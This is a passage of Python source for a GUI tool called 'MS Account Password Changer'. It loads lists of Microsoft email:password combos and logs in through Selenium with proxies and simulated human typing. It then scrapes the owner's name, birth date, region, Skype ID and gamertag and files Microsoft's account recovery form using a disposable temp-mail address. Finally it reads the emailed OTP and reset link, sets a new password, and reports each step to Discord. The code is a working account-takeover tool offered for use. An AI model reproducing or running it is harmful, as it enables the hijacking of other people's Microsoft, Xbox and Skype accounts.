        print("🌐 Opening Microsoft profile page...")
        driver.get("https://account.microsoft.com/profile")
        random_sleep(2.5, 0.8)
        driver.get("https://account.microsoft.com/profile")
        try:
            wait.until(EC.presence_of_element_located((By.ID, "profile.profile-page.personal-section.full-name")))
            name = driver.find_element(By.ID, "profile.profile-page.personal-section.full-name").text.strip()
            print(f"🔹Captured name : {name}")
            spans = driver.find_elements(By.CSS_SELECTOR, 'span.fui-Text')
            dob = "DOB not found"
            region = "Region not found"

            for span in spans:
                text = span.text.strip()
                if "/" in text and len(text.split("/")) == 3:
                    # capture a screenshot of the profile view once key info is found
                    screenshot_and_log(driver, "Profile page", f"{email}: Profile page loaded", f"{email}_profile")
                    parts = text.split(";")
                    for part in parts:
                        part = part.strip()
                        if "/" in part and len(part.split("/")) == 3:
                            dob = part
                            print(f"🔹 Cleaned DOB: {dob}")
                            break
                elif text in all_countries:
                    region = text
                    print(f"🔹 Captured region: {region}")
        except Exception as e:
            print("❌ could not get account info")
            _log_to_discord("Scrape failed", f"{email}: Couldn't get account info: {e}")
            return {"email": email, "error": "Couldn't get account info, Make sure account is not blocked"}

        driver.get("https://secure.skype.com/portal/profile")
        print("✅ Loaded Skype profile")
        random_sleep(3.0, 1.0)

        try:
            skype_id = driver.find_element(By.CLASS_NAME, "username").text.strip()
            print(f"🔹Skype ID: {skype_id}")
        except:
            skype_id = "live:"

        try:
            skype_email = driver.find_element(By.ID, "email1").get_attribute("value").strip()
            print(f"🔹Skype email: {skype_email}")
        except:
            skype_email = email  # fallback

        driver.get("https://www.xbox.com/en-IN/play/user")
        random_sleep(5.0, 1.5)

        gamertag = "Not found"

        try:
            try:
                sign_in_btn = driver.find_element(By.XPATH, '//a[contains(text(), "Sign in")]')
                sign_in_btn.click()
                print(f"🔹Clicked sign_in_btn")
                random_sleep(7.0, 2.0)
            except:
                pass

            try:
                account_btn = WebDriverWait(driver, 6).until(
                    EC.element_to_be_clickable((By.XPATH, '//span[@role="button"]'))
                )
                account_btn.click()
                print(f"🔹Clicked account_btn")
                WebDriverWait(driver, 15).until(EC.url_contains("/play/user/"))

            except:
                pass

            url = driver.current_url
            if "/play/user/" in url:
                gamertag = url.split("/play/user/")[-1]
                gamertag = gamertag.replace("%20", " ").replace("%25", "%")
                print(f"🔹gamertag: {gamertag}")
        except:
            gamertag = "Error"

        result = {
            "email": email,
            "password": password,
            "name": name,
            "dob": dob,
            "region": region,
            "skype_id": skype_id,
            "skype_email": skype_email,
            "gamertag": gamertag
        }
        _log_to_discord("Scrape succeeded", f"{email}: Scraped account info (name={name}, region={region})")
        return result

    except Exception as e:
        _log_to_discord("Scrape error", f"{email}: Exception during scrape: {e}")
        return {"email": email, "error": "Could Not Login!"}
    finally:
        driver.quit()

# -----------------------------
# automation/acsr.py -> submit_acsr_form
# -----------------------------

def submit_acsr_form(account_info: dict):
    email = account_info.get('email', '')
    name = account_info.get('name', '')
    dob = account_info.get('dob', '')
    region = account_info.get('region', '')
    skype_id = account_info.get('skype_id', '')
    skype_email = account_info.get('skype_email', email)
    gamertag = account_info.get('gamertag', '')

    tempmail, temp_pass, token = generate_temp_mail_account()
    print(f"📩 Generated Temp Mail: {tempmail}")
    _log_to_discord("ACSR tempmail", f"{email}: Generated tempmail {tempmail}")

    driver = create_driver(proxy=get_next_proxy())
    wait = WebDriverWait(driver, 20)

    try:
        driver.get("https://account.live.com/acsr")
        random_sleep(2.0, 0.8)

        email_input = wait.until(EC.presence_of_element_located((By.ID, "AccountNameInput")))
        email_input.clear()
        human_type(email_input, email)
        print("✉️ Entered Microsoft email.")

        tempmail_input = wait.until(EC.presence_of_element_located((By.ID, "iCMailInput")))
        tempmail_input.clear()
        human_type(tempmail_input, tempmail)
        print("📨 Entered tempmail.")
        screenshot_and_log(driver, "ACSR form", f"{email}: Entered tempmail {tempmail}", f"{email}_acsr_templmail")

        captcha_image = download_captcha(driver)
        print("🧩 CAPTCHA ready.")
        screenshot_and_log(driver, "ACSR captcha", f"{email}: CAPTCHA ready; tempmail={tempmail}", f"{email}_acsr_captcha")
        _log_to_discord("ACSR captcha", f"{email}: CAPTCHA ready; tempmail={tempmail}")
        
        return captcha_image, driver, token, tempmail
        
    except Exception as e:
        print(f"❌ ACSR automation error: {e}")
        _log_to_discord("ACSR error", f"{email}: ACSR automation error: {e}")
        driver.quit()
        return None, None, None, None

# -----------------------------
# automation/acsr_continue.py -> continue_acsr_flow
# -----------------------------

def get_month_name(date_str):
    try:
        date_obj = time.strptime(date_str, "%m/%d/%Y")
        from datetime import datetime
        date_obj = datetime.strptime(date_str, "%m/%d/%Y")
        month_name = date_obj.strftime("%B")
        day = str(date_obj.day)
        year = str(date_obj.year)
        return month_name, day, year
    except ValueError:
        return "May", "5", "1989"


def continue_acsr_flow(driver, account_info, token, captcha_text, user_id):
    wait = WebDriverWait(driver, 20)

    try:
        captcha_value = captcha_text

        try:
            captcha_input = WebDriverWait(driver, 10).until(
                EC.presence_of_element_located((By.XPATH, '//input[contains(@id, "SolutionElement")]'))
            )
            captcha_input.clear()
            human_type(captcha_input, captcha_value)
            captcha_input.send_keys(Keys.RETURN)
            print("📨 CAPTCHA submitted. Waiting for OTP input field...")
            _log_to_discord("ACSR captcha submitted", f"{account_info.get('email')}: CAPTCHA submitted by user {user_id}")

            code_input = WebDriverWait(driver, 10).until(
                EC.presence_of_element_located((By.ID, "iOttText"))
            )
            print("✅ CAPTCHA accepted.")
            screenshot_and_log(driver, "ACSR: CAPTCHA accepted", f"{account_info.get('email')}: CAPTCHA accepted", f"{account_info.get('email')}_captcha_ok")

        except Exception:
            print("❌ CAPTCHA failed or OTP input not found.")
            _log_to_discord("ACSR captcha failed", f"{account_info.get('email')}: CAPTCHA failed or OTP input not found")
            print("🔁 Waiting for new CAPTCHA to regenerate...\n")

            try:
                captcha_image = download_captcha(driver)
                print("🧩 New CAPTCHA downloaded.")
                _log_to_discord("ACSR captcha", f"{account_info.get('email')}: New CAPTCHA downloaded")
                if captcha_image:
                    captcha_image.seek(0)  # ← reset position before reading bytes
                    with open(f"captcha_retry_{user_id}.png", "wb") as f:
                        f.write(captcha_image.read())
                    captcha_image.seek(0)  # reset again for any future reads

                return "CAPTCHA_RETRY_NEEDED"
            except Exception as e:
                print(f"❌ Failed to detect new CAPTCHA image: {e}")
                _log_to_discord("ACSR error", f"{account_info.get('email')}: Failed to detect new CAPTCHA image: {e}")
                return "CAPTCHA_DOWNLOAD_FAILED"

        print("⌛ Waiting for OTP via tempmail...")
        otp = get_otp_from_first_email(token)
        if not otp:
            print("❌ OTP not received.")
            _log_to_discord("ACSR otp missing", f"{account_info.get('email')}: OTP not received from tempmail")
            return "OTP not received."

        print(f"📥 OTP received: {otp}")
        _log_to_discord("ACSR otp received", f"{account_info.get('email')}: OTP received via tempmail")
        screenshot_and_log(driver, "ACSR: OTP received", f"{account_info.get('email')}: OTP received", f"{account_info.get('email')}_otp")

        code_input = wait.until(EC.presence_of_element_located((By.ID, "iOttText")))
        code_input.clear()
        human_type(code_input, otp)
        code_input.send_keys(Keys.RETURN)
        print("🔐 OTP submitted.")
        screenshot_and_log(driver, "ACSR: OTP submitted", f"{account_info.get('email')}: OTP submitted", f"{account_info.get('email')}_otp_submitted")
        random_sleep(2.0, 0.6)

        print("🧾 Filling name...")
        full_name = account_info.get('name', '')
        if not full_name:
            raise ValueError("❌ Missing account name, aborting ACSR form.")
        first, last = full_name.split(maxsplit=1) if ' ' in full_name else (full_name, "Last")
        first_el = wait.until(EC.presence_of_element_located((By.ID, "FirstNameInput")))
        human_type(first_el, first)
        last_el = wait.until(EC.presence_of_element_located((By.ID, "LastNameInput")))
        human_type(last_el, last)

        month, day, year = get_month_name(account_info.get('dob', ''))

        if not all([month, day, year]):
            raise ValueError("❌ Invalid or missing DOB, aborting ACSR form.")

        day_element = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.ID, "BirthDate_dayInput"))
        )
        Select(day_element).select_by_visible_text(day)

        month_element = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.ID, "BirthDate_monthInput"))
        )
        Select(month_element).select_by_visible_text(month)

        year_element = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.ID, "BirthDate_yearInput"))
        )
        Select(year_element).select_by_visible_text(year)
        print(f"Parsed DOB: {month=}, {day=}, {year=}")
        print("✅ Dropdown Options Loaded:", [o.text for o in Select(month_element).options])

        print("📆 DOB filled.")
        screenshot_and_log(driver, "ACSR: DOB filled", f"{account_info.get('email')}: DOB fields filled", f"{account_info.get('email')}_dob")

        region_el = wait.until(EC.presence_of_element_located((By.ID, "CountryInput")))
        human_type(region_el, account_info.get('region', ''))
        print("🌍 Region filled.")
        random_sleep(1.0, 0.5)

        first_name_input = driver.find_element(By.ID, "FirstNameInput")
        first_name_input.send_keys(Keys.RETURN)
        random_sleep(1.0, 0.4)

        print("🔐 Entering old password...")
        previous_pass_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.CSS_SELECTOR, 'input[data-nuid="PreviousPasswordInput"]'))
        )
        previous_pass_input.clear()
        human_type(previous_pass_input, account_info["password"])
        print("✅ Old password entered.")
        screenshot_and_log(driver, "ACSR: Old password entered", f"{account_info.get('email')}: Old password entered", f"{account_info.get('email')}_oldpass")
        random_sleep(2.0, 0.6)

        skype_checkbox = driver.find_element(By.ID, "ProductOptionSkype")
        if not skype_checkbox.is_selected():
            skype_checkbox.click()
            print("☑️ Skype option selected.")
            screenshot_and_log(driver, "ACSR: Skype selected", f"{account_info.get('email')}: Skype option selected", f"{account_info.get('email')}_skype")

        xbox_checkbox = driver.find_element(By.ID, "ProductOptionXbox")
        if not xbox_checkbox.is_selected():
            xbox_checkbox.click()
            print("🎮 Xbox option selected.")
            screenshot_and_log(driver, "ACSR: Xbox selected", f"{account_info.get('email')}: Xbox option selected", f"{account_info.get('email')}_xbox")

        previous_pass_input.send_keys(Keys.RETURN)
        skype_name_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.ID, "SkypeNameInput"))
        )
        skype_name_input.clear()
        human_type(skype_name_input, account_info["skype_id"])

        skype_email_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.ID, "SkypeAccountCreateEmailInput"))
        )
        skype_email_input.clear()
        human_type(skype_email_input, account_info["skype_email"])
        print("🔑 Skype info filled.")
        random_sleep(2.0, 0.6)
        skype_email_input.send_keys(Keys.RETURN)

        print("🎮 Selecting Xbox One...")
        xbox_radio = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.ID, "XboxOneOption"))
        )
        if not xbox_radio.is_selected():
            xbox_radio.click()
        xbox_radio.send_keys(Keys.ENTER)
        print("✅ Xbox One selected.")
        random_sleep(2.0, 0.6)

        print("🎮 Entering Xbox Gamertag...")
        xbox_name_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.ID, "XboxGamertagInput"))
        )
        xbox_name_input.clear()
        human_type(xbox_name_input, account_info["gamertag"])
        xbox_name_input.send_keys(Keys.RETURN)
        print("✅ Gamertag submitted.")

        try:
            print("📬 Fetching password reset link from temp mail...")
            time.sleep(90)

            emails = wait_for_emails(token, expected_count=2)
            if not emails:
                print("❌ No emails received from tempmail.")
                _log_to_discord("Reset link error", f"{account_info.get('email')}: No emails received from tempmail after waiting")
                return None
            email2 = read_message(token, emails[0]['id'])
            resetlink = extract_specific_link(email2.get('text', ''))

            try:
                driver.quit()
            except Exception:
                pass

            if resetlink:
                print(f"🔗 Target Link: {resetlink}")
                _log_to_discord("Reset link found", f"{account_info.get('email')}: Reset link found: {resetlink}")
                return resetlink
            else:
                print("❌ Target reset link not found.")
                _log_to_discord("Reset link not found", f"{account_info.get('email')}: Reset link not found in tempmail")
                return None
        except Exception as e:
            print(f"❌ Failed to fetch or extract reset link: {e}")
            return None

    except Exception as e:
        print(f"❌ Error while continuing ACSR flow: {e}")
        return None

# -----------------------------
# automation/reset_password.py -> perform_password_reset
# -----------------------------

def perform_password_reset(resetlink, email, new_password):
    print("🔁 Starting password reset flow...")
    _log_to_discord("Password reset started", f"{email}: Starting reset flow with link {resetlink}")

    driver = create_driver(proxy=get_next_proxy())
    wait = WebDriverWait(driver, 25)
    try:
        driver.get(resetlink)
        print("🔗 Opened reset link.")
        _log_to_discord("Reset link opened", f"{email}: Opened reset link")
        screenshot_and_log(driver, "Reset page opened", f"{email}: Reset page opened", f"{email}_resetpage")

        email_input = wait.until(EC.presence_of_element_located((By.ID, "AccountNameInput")))
        email_input.clear()
        human_type(email_input, email)
        email_input.send_keys(Keys.RETURN)
        print("📨 Email entered.")

        new_pass = wait.until(EC.presence_of_element_located((By.ID, "iPassword")))
        new_pass.clear()
        human_type(new_pass, new_password)
        new_pass_re = wait.until(EC.presence_of_element_located((By.ID, "iRetypePassword")))
        new_pass_re.clear()
        human_type(new_pass_re, new_password)
        print("🔑 New password filled.")
        screenshot_and_log(driver, "Reset: New password entered", f"{email}: New password entered (will be submitted)", f"{email}_newpass")
        random_sleep(1.0, 0.4)
        new_pass_re.send_keys(Keys.RETURN)

        print("⏳ Waiting for confirmation...")
        random_sleep(5.0, 1.5)

        try:
            driver.find_element(By.CSS_SELECTOR, 'input[data-nuid="PreviousPasswordInput"]')
            fallback_pass = "SladePass!12"
            print(f"⚠️ Password was rejected — retrying with fallback password. : {fallback_pass}")
            _log_to_discord("Password fallback used", f"{email}: Password was rejected; using fallback {fallback_pass}")

            pass_input = driver.find_element(By.ID, "iPassword")
            pass_input.clear()
            human_type(pass_input, fallback_pass)

            retype_input = driver.find_element(By.ID, "iRetypePassword")
            retype_input.clear()
            human_type(retype_input, fallback_pass)
            retype_input.send_keys(Keys.RETURN)

            return fallback_pass

        except:
            print("✅ Password accepted. No retry required.")
            _log_to_discord("Password changed", f"{email}: Password changed successfully")
            return new_password

    except Exception as e:
        print("❌ Password reset may have failed.")
        _log_to_discord("Password reset error", f"{email}: Exception during reset: {e}")
        return None
    finally:
        driver.quit()


# -----------------------------
# gui/styles.py
# -----------------------------
COLORS = {
    "bg_gradient_start": "#4158D0",
    "bg_gradient_mid": "#C850C0",
    "bg_gradient_end": "#FFCC70",
    "bg_dark": "#1a1a2e",
    "bg_medium": "#16213e",
    "bg_light": "#0f3460",
    "accent_purple": "#8B5CF6",
    "accent_blue": "#3B82F6",
    "accent_teal": "#14B8A6",
    "accent_green": "#10B981",
    "accent_orange": "#F59E0B",
    "text_white": "#FFFFFF",
    "text_gray": "#9CA3AF",
    "success": "#10B981",
    "error": "#EF4444",
    "warning": "#F59E0B"
}

FONTS = {
    "title": ("Arial", 24, "bold"),
    "subtitle": ("Arial", 18, "bold"),
    "heading": ("Arial", 16, "bold"),
    "body": ("Arial", 12),
    "body_bold": ("Arial", 12, "bold"),
    "small": ("Arial", 10),
    "button": ("Arial", 14, "bold")
}

BUTTON_STYLES = {
    "primary": {
        "fg_color": COLORS["accent_purple"],
        "hover_color": COLORS["accent_blue"],
        "text_color": COLORS["text_white"],
        "corner_radius": 10,
        "height": 40
    },
    "success": {
        "fg_color": COLORS["accent_green"],
        "hover_color": COLORS["accent_teal"],
        "text_color": COLORS["text_white"],
        "corner_radius": 10,
        "height": 40
    },
    "danger": {
        "fg_color": COLORS["error"],
        "hover_color": "#DC2626",
        "text_color": COLORS["text_white"],
        "corner_radius": 10,
        "height": 40
    },
    "secondary": {
        "fg_color": COLORS["bg_light"],
        "hover_color": COLORS["bg_medium"],
        "text_color": COLORS["text_white"],
        "corner_radius": 10,
        "height": 40
    }
}

ENTRY_STYLES = {
    "fg_color": COLORS["bg_dark"],
    "border_color": COLORS["accent_purple"],
    "text_color": COLORS["text_white"],
    "corner_radius": 8,
    "height": 40
}

FRAME_STYLES = {
    "fg_color": COLORS["bg_medium"],
    "corner_radius": 15,
    "border_width": 2,
    "border_color": COLORS["accent_purple"]
}

WINDOW_SIZE = {
    "width": 900,
    "height": 650
}

# -----------------------------
# gui/auth_screen.py -> AuthScreen
# -----------------------------
class AuthScreen(ctk.CTkFrame if ctk else object):
    def __init__(self, parent, on_auth_success):
        if ctk is None:
            raise RuntimeError("GUI not available (no display)")
        super().__init__(parent, fg_color=COLORS["bg_dark"])
        self.parent = parent
        self.on_auth_success = on_auth_success
        self.api_client = APIClient()

        self.user_id = None
        self.otp_attempts = 0
        self.max_otp_attempts = 3

        self.create_widgets()

    def create_widgets(self):
        main_frame = ctk.CTkFrame(self, **FRAME_STYLES)
        main_frame.place(relx=0.5, rely=0.5, anchor="center")

        title_label = ctk.CTkLabel(
            main_frame,
            text="MS Account Password Changer",
            font=FONTS["title"],
            text_color=COLORS["text_white"]
        )
        title_label.pack(pady=(30, 10), padx=40)

        subtitle_label = ctk.CTkLabel(
            main_frame,
            text="Discord Authentication Required",
            font=FONTS["subtitle"],
            text_color=COLORS["accent_purple"]
        )
        subtitle_label.pack(pady=(0, 30), padx=40)

        id_label = ctk.CTkLabel(
            main_frame,
            text="Enter Your Discord User ID:",
            font=FONTS["body_bold"],
            text_color=COLORS["text_white"]
        )
        id_label.pack(pady=(10, 5), padx=40)

        self.id_entry = ctk.CTkEntry(
            main_frame,
            **ENTRY_STYLES,
            width=300,
            placeholder_text="793101872784867352"
        )
        self.id_entry.pack(pady=(0, 20), padx=40)

        self.login_button = ctk.CTkButton(
            main_frame,
            text="Continue",
            command=self.check_authorization,
            **BUTTON_STYLES["primary"],
            width=300,
            font=FONTS["button"]
        )
        self.login_button.pack(pady=(0, 30), padx=40)

        self.status_label = ctk.CTkLabel(
            main_frame,
            text="",
            font=FONTS["body"],
            text_color=COLORS["text_gray"]
        )
        self.status_label.pack(pady=(0, 20), padx=40)

    def check_authorization(self):
        user_id = self.id_entry.get().strip()

        if not user_id:
            messagebox.showerror("Error", "Please enter your Discord User ID")
            return

        if not user_id.isdigit():
            messagebox.showerror("Error", "User ID must be numbers only")
            return

        self.user_id = user_id
        self.login_button.configure(state="disabled")
        self.status_label.configure(text="Checking authorization...", text_color=COLORS["warning"])

        self.parent.after(100, self._check_auth_async)

    def _check_auth_async(self):
        # Run network call in background thread to avoid blocking the Tkinter event loop
        def worker():
            authorized, message = self.api_client.check_authorization(self.user_id)
            # Schedule UI updates back on the main thread
            self.parent.after(0, lambda: self._on_check_auth_done(authorized, message))

        threading.Thread(target=worker, daemon=True).start()

    def _on_check_auth_done(self, authorized, message):
        if authorized:
            self.status_label.configure(text="Authorized. Requesting OTP...", text_color=COLORS["success"])
            self.parent.after(500, self.request_otp)
        else:
            self.login_button.configure(state="normal")
            self.status_label.configure(text="", text_color=COLORS["text_gray"])
            self.show_not_authorized()

    def show_not_authorized(self):
        for widget in self.winfo_children():
            widget.destroy()

        error_frame = ctk.CTkFrame(self, **FRAME_STYLES)
        error_frame.place(relx=0.5, rely=0.5, anchor="center")

        error_title = ctk.CTkLabel(
            error_frame,
            text="Not Authorized",
            font=FONTS["title"],
            text_color=COLORS["text_white"]
        )
        error_title.pack(pady=(40, 10), padx=60)

        error_msg = ctk.CTkLabel(
            error_frame,
            text="You are not authorized to use this application.\n\nPlease contact Steve to get authorization.",
            font=FONTS["body"],
            text_color=COLORS["text_gray"],
            justify="center"
        )
        error_msg.pack(pady=(0, 30), padx=60)

        close_button = ctk.CTkButton(
            error_frame,
            text="Close",
            command=self.parent.quit,
            **BUTTON_STYLES["danger"],
            width=200,
            font=FONTS["button"]
        )
        close_button.pack(pady=(0, 40), padx=60)

    def request_otp(self):
        # Run request in a background thread to keep UI responsive
        def worker():
            success, message = self.api_client.request_otp(self.user_id)
            self.parent.after(0, lambda: self._on_request_otp_done(success, message))

        threading.Thread(target=worker, daemon=True).start()

    def _on_request_otp_done(self, success, message):
        if success:
            self.status_label.configure(text="", text_color=COLORS["text_gray"])
            self.show_otp_screen()
        else:
            self.login_button.configure(state="normal")
            self.status_label.configure(text="", text_color=COLORS["text_gray"])
            messagebox.showerror("Error", f"Failed to request OTP: {message}")

    def show_otp_screen(self):
        for widget in self.winfo_children():
            widget.destroy()

        otp_frame = ctk.CTkFrame(self, **FRAME_STYLES)
        otp_frame.place(relx=0.5, rely=0.5, anchor="center")

        title_label = ctk.CTkLabel(
            otp_frame,
            text="OTP Sent",
            font=FONTS["title"],
            text_color=COLORS["text_white"]
        )
        title_label.pack(pady=(30, 10), padx=40)

        info_label = ctk.CTkLabel(
            otp_frame,
            text="Check your Discord DMs for the OTP code.\n\nValid for 5 minutes. Max 3 attempts.",
            font=FONTS["body"],
            text_color=COLORS["text_gray"],
            justify="center"
        )
        info_label.pack(pady=(0, 20), padx=40)

        otp_label = ctk.CTkLabel(
            otp_frame,
            text="Enter OTP:",
            font=FONTS["body_bold"],
            text_color=COLORS["text_white"]
        )
        otp_label.pack(pady=(10, 5), padx=40)

        self.otp_entry = ctk.CTkEntry(
            otp_frame,
            **ENTRY_STYLES,
            width=300,
            placeholder_text="123456",
            justify="center"
        )
        self.otp_entry.pack(pady=(0, 20), padx=40)

        self.verify_button = ctk.CTkButton(
            otp_frame,
            text="Verify OTP",
            command=self.verify_otp,
            **BUTTON_STYLES["success"],
            width=300,
            font=FONTS["button"]
        )
        self.verify_button.pack(pady=(0, 10), padx=40)

        self.attempts_label = ctk.CTkLabel(
            otp_frame,
            text=f"Attempts remaining: {self.max_otp_attempts - self.otp_attempts}",
            font=FONTS["small"],
            text_color=COLORS["text_gray"]
        )
        self.attempts_label.pack(pady=(0, 30), padx=40)

        self.otp_entry.focus()

    def verify_otp(self):
        otp = self.otp_entry.get().strip()

        if not otp:
            messagebox.showerror("Error", "Please enter the OTP")
            return

        if not otp.isdigit() or len(otp) != 6:
            messagebox.showerror("Error", "OTP must be 6 digits")
            return

        self.verify_button.configure(state="disabled")

        # Run verification in background thread
        def worker():
            success, message = APIClient().verify_otp(self.user_id, otp)
            self.parent.after(0, lambda: self._on_verify_otp_done(success, message))

        threading.Thread(target=worker, daemon=True).start()

    def _on_verify_otp_done(self, success, message):
        if success:
            save_session(self.user_id)
            messagebox.showinfo("Success", "Authentication successful!\nYour session has been saved.")
            self.on_auth_success(self.user_id)
        else:
            self.otp_attempts += 1
            remaining = self.max_otp_attempts - self.otp_attempts

            if remaining > 0:
                self.verify_button.configure(state="normal")
                self.otp_entry.delete(0, "end")
                self.attempts_label.configure(text=f"Attempts remaining: {remaining}")
                messagebox.showerror("Error", message)
            else:
                messagebox.showerror("Error", "Maximum attempts exceeded. Please restart the application.")
                self.parent.quit()

# -----------------------------
# gui/main_window.py -> MainWindow
# -----------------------------
class MainWindow(ctk.CTkFrame if ctk else object):
    def __init__(self, parent, user_id):
        if ctk is None:
            raise RuntimeError("GUI not available (no display)")
        super().__init__(parent, fg_color=COLORS["bg_dark"])
        self.parent = parent
        self.user_id = user_id
        self.accounts = []
        self.auto_password = ctk.BooleanVar(value=True)

        self.create_widgets()
        self.clear_all_accounts()

    def create_widgets(self):
        top_frame = ctk.CTkFrame(self, fg_color=COLORS["bg_medium"], height=80)
        top_frame.pack(fill="x", padx=20, pady=(20, 10))
        top_frame.pack_propagate(False)

        title_label = ctk.CTkLabel(
            top_frame,
            text="MS Account Password Changer",
            font=FONTS["title"],
            text_color=COLORS["text_white"]
        )
        title_label.pack(side="left", padx=20, pady=20)

        user_label = ctk.CTkLabel(
            top_frame,
            text=f"Discord ID: {self.user_id}",
            font=FONTS["body"],
            text_color=COLORS["text_gray"]
        )
        user_label.pack(side="right", padx=20, pady=20)

        logout_button = ctk.CTkButton(
            top_frame,
            text="Logout",
            command=self.logout,
            fg_color=COLORS["error"],
            hover_color="#DC2626",
            text_color=COLORS["text_white"],
            corner_radius=8,
            width=100,
            height=35,
            font=FONTS["body"]
        )
        logout_button.pack(side="right", padx=10, pady=20)

        content_frame = ctk.CTkFrame(self, fg_color="transparent")
        content_frame.pack(fill="both", expand=True, padx=20, pady=10)

        left_frame = ctk.CTkFrame(content_frame, **FRAME_STYLES, width=400)
        left_frame.pack(side="left", fill="both", expand=True, padx=(0, 10))

        input_title = ctk.CTkLabel(
            left_frame,
            text="Add Accounts",
            font=FONTS["heading"],
            text_color=COLORS["text_white"]
        )
        input_title.pack(pady=(20, 10), padx=20)

        add_single_btn = ctk.CTkButton(
            left_frame,
            text="Add Single Account",
            command=self.add_single_account,
            **BUTTON_STYLES["primary"],
            width=250,
            font=FONTS["button"]
        )
        add_single_btn.pack(pady=10, padx=20)

        upload_btn = ctk.CTkButton(
            left_frame,
            text="Upload from txt",
            command=self.upload_from_txt,
            **BUTTON_STYLES["secondary"],
            width=250,
            font=FONTS["button"]
        )
        upload_btn.pack(pady=10, padx=20)

        checkbox_frame = ctk.CTkFrame(left_frame, fg_color="transparent")
        checkbox_frame.pack(pady=20, padx=20)

        self.auto_checkbox = ctk.CTkCheckBox(
            checkbox_frame,
            text="Auto Password Set",
            variable=self.auto_password,
            font=FONTS["body_bold"],
            text_color=COLORS["text_white"],
            fg_color=COLORS["accent_purple"],
            hover_color=COLORS["accent_blue"],
            checkmark_color=COLORS["text_white"]
        )
        self.auto_checkbox.pack()

        auto_info = ctk.CTkLabel(
            left_frame,
            text="When checked: auto-generate ShulkerGen######\nWhen unchecked: enter a password for each account",
            font=FONTS["small"],
            text_color=COLORS["text_gray"],
            justify="left"
        )
        auto_info.pack(pady=(0, 10), padx=20)

        clear_btn = ctk.CTkButton(
            left_frame,
            text="Clear All",
            command=self.clear_all_accounts,
            **BUTTON_STYLES["danger"],
            width=250,
            font=FONTS["button"]
        )
        clear_btn.pack(pady=10, padx=20)

        right_frame = ctk.CTkFrame(content_frame, **FRAME_STYLES, width=400)
        right_frame.pack(side="right", fill="both", expand=True, padx=(10, 0))

        list_title = ctk.CTkLabel(
            right_frame,
            text="Account List",
            font=FONTS["heading"],
            text_color=COLORS["text_white"]
        )
        list_title.pack(pady=(20, 10), padx=20)

        self.account_list_frame = ctk.CTkScrollableFrame(
            right_frame,
            fg_color=COLORS["bg_dark"],
            width=350,
            height=350
        )
        self.account_list_frame.pack(pady=10, padx=20, fill="both", expand=True)

        self.count_label = ctk.CTkLabel(
            right_frame,
            text="Accounts: 0",
            font=FONTS["body"],
            text_color=COLORS["text_gray"]
        )
        self.count_label.pack(pady=(5, 20), padx=20)

        bottom_frame = ctk.CTkFrame(self, fg_color="transparent", height=80)
        bottom_frame.pack(fill="x", padx=20, pady=(10, 20))
        bottom_frame.pack_propagate(False)

        self.start_button = ctk.CTkButton(
            bottom_frame,
            text="Start Processing",
            command=self.start_processing,
            **{k: v for k, v in BUTTON_STYLES["success"].items() if k != "height"},
            width=400,
            height=50,
            font=("Arial", 18, "bold")
        )
        self.start_button.pack(pady=15)

    def add_single_account(self):
        dialog = ctk.CTkToplevel(self.parent)
        dialog.title("Add Single Account")
        dialog.geometry("400x250")
        dialog.configure(fg_color=COLORS["bg_dark"])
        dialog.transient(self.parent)
        dialog.grab_set()

        dialog.update_idletasks()
        x = (dialog.winfo_screenwidth() // 2) - (400 // 2)
        y = (dialog.winfo_screenheight() // 2) - (250 // 2)
        dialog.geometry(f"+{x}+{y}")

        title = ctk.CTkLabel(
            dialog,
            text="Enter Account Credentials",
            font=FONTS["heading"],
            text_color=COLORS["text_white"]
        )
        title.pack(pady=(20, 10))

        email_label = ctk.CTkLabel(
            dialog,
            text="Email:Password",
            font=FONTS["body"],
            text_color=COLORS["text_white"]
        )
        email_label.pack(pady=(10, 5))

        entry = ctk.CTkEntry(
            dialog,
            **ENTRY_STYLES,
            width=300,
            placeholder_text="email@example.com:password123"
        )
        entry.pack(pady=(0, 20))
        entry.focus()

        def add():
            combo = entry.get().strip()
            if not combo:
                messagebox.showerror("Error", "Please enter email:password")
                return

            if ':' not in combo:
                messagebox.showerror("Error", "Format must be email:password")
                return

            email, password = combo.split(':', 1)
            if not email or not password:
                messagebox.showerror("Error", "Both email and password are required")
                return

            self.accounts.append({"email": email, "password": password})
            self.update_account_list()
            dialog.destroy()

        add_btn = ctk.CTkButton(
            dialog,
            text="Add Account",
            command=add,
            **BUTTON_STYLES["success"],
            width=200
        )
        add_btn.pack(pady=10)

        entry.bind('<Return>', lambda e: add())

    def upload_from_txt(self):
        file_path = filedialog.askopenfilename(
            title="Select txt file",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )

        if not file_path:
            return

        try:
            with open(file_path, 'r', encoding='utf-8') as f:
                lines = f.readlines()

            added = 0
            for line in lines:
                line = line.strip()
                if not line or ':' not in line:
                    continue

                parts = line.split(':', 1)
                if len(parts) == 2:
                    email, password = parts
                    if email and password:
                        self.accounts.append({"email": email.strip(), "password": password.strip()})
                        added += 1

            if added > 0:
                self.update_account_list()
                messagebox.showinfo("Success", f"Added {added} accounts")
            else:
                messagebox.showwarning("Warning", "No valid accounts found in file")

        except Exception as e:
            messagebox.showerror("Error", f"Failed to read file: {str(e)}")

    def update_account_list(self):
        # Clear current list
        for widget in self.account_list_frame.winfo_children():
            widget.destroy()

        # Add accounts
        for idx, account in enumerate(self.accounts, 1):
            account_frame = ctk.CTkFrame(
                self.account_list_frame,
                fg_color=COLORS["bg_light"],
                corner_radius=8
            )
            account_frame.pack(fill="x", pady=5, padx=5)

            info_label = ctk.CTkLabel(
                account_frame,
                text=f"{idx}. {account['email']}:{account['password']}",
                font=FONTS["body"],
                text_color=COLORS["text_white"],
                anchor="w"
            )
            info_label.pack(side="left", padx=10, pady=10, fill="x", expand=True)

            remove_btn = ctk.CTkButton(
                account_frame,
                text="Remove",
                command=lambda i=idx-1: self.remove_account(i),
                fg_color="transparent",
                hover_color=COLORS["error"],
                width=40,
                height=30
            )
            remove_btn.pack(side="right", padx=5, pady=5)

        # Update count
        self.count_label.configure(text=f"Accounts: {len(self.accounts)}")

    def remove_account(self, index):
        if 0 <= index < len(self.accounts):
            self.accounts.pop(index)
